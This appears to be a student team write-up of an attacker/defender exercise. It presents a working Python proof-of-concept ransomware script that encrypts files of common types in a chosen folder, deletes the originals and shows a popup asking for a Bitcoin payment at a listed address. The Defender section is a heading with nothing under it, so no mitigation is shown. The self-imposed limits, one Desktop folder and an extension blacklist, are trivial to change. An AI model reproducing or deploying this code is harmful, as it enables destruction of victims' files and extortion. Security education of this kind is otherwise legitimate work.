💀👼In this team activity we are going to wear two hats.  The attacker will create proof of concept ransomware and the defender will seek to mitigate the threat.  This is the dichotomy of cyber security that we must deal with.

## Attacker
As the attacker, we wanted to create a basic Python script that will use an encryption key to encrypt an entire file directory. As we are using this on our own devices, we wanted to put some safeguards in place. These safeguards included:

* Targetting a SPECIFIC file directory on the Desktop, not the entire computer file directory.
* Allowing the encryption to target .txt, .pdf, .docx, etc.
* Blacklisting the encryption of .sys, .ini, .exe, etc. (The more important files you don't want encrypted in case the specific file directory doesn't work.)

We then wanted to make a "Decrypter" to decrypt the files we encrypted. This was simple to do as we reused the same key we used to encrypt the files in the first place.

## Encryption Code
```
import os
from cryptography.fernet import Fernet
import tkinter as tk
from tkinter import messagebox
import sys
import time

# Generate Encryption Key
key = Fernet.generate_key()

# String Key in a file
with open ('filekey.key', 'wb') as filekey:
    filekey.write(key)

# Function to Encrypt Files
def encrypt_file(file_path, key):
    fernet = Fernet(key)
    with open(file_path, 'rb') as file:
        file_data = file.read()
        encrypted_data = fernet.encrypt(file_data)
    with open(file_path + '.encrypted', 'wb') as encrypted_file:
        encrypted_file.write(encrypted_data)

# Popup Message ("You got hit by ransomware!") or something
def show_popup(message):
    root = tk.Tk()
    root.withdraw()  # Hide the main window

    messagebox.showinfo("Important Message", message)

    root.mainloop()

# Directory to encrypt files from
directory_path = "C:\\Users\\micah\\Desktop\\EncryptMe"

# List of allowed file extensions to encrypt
allowed_extensions = ['.txt', '.pdf', '.docx', '.jpg', '.png', '.mp3', '.mp4']

# List of blacklisted system-related file extensions
blacklisted_extensions = ['.dll', '.exe', '.sys', '.ini']

for root, dirs, files in os.walk(directory_path):
    for file in files:
        file_path = os.path.join(root, file)
        file_extension = os.path.splitext(file_path)[1]

        if file_extension.lower() in allowed_extensions and file_extension.lower() not in blacklisted_extensions:
            encrypt_file(file_path, key)
            print(f"File '{file_path}' would be encrypted.")
            time.sleep(1)
            os.remove(file_path)
            print(f"Original file '{file_path}' has been deleted.")

# Ransomware Popup
message_text = "You just got hit by Ransomware! Pay $5 in Bitcoin to this Address (I need to buy Coffee): bc1qf0ynzyjsl3zs63jn7xr5hjrdkad9xpexyafxuj"
show_popup(message_text)

sys.exit()





# Useful Docs
# https://www.geeksforgeeks.org/encrypt-and-decrypt-files-using-python/
# https://stackoverflow.com/questions/73088119/how-would-i-encrypt-a-list-of-files-in-python-using-fernet
```

## Defender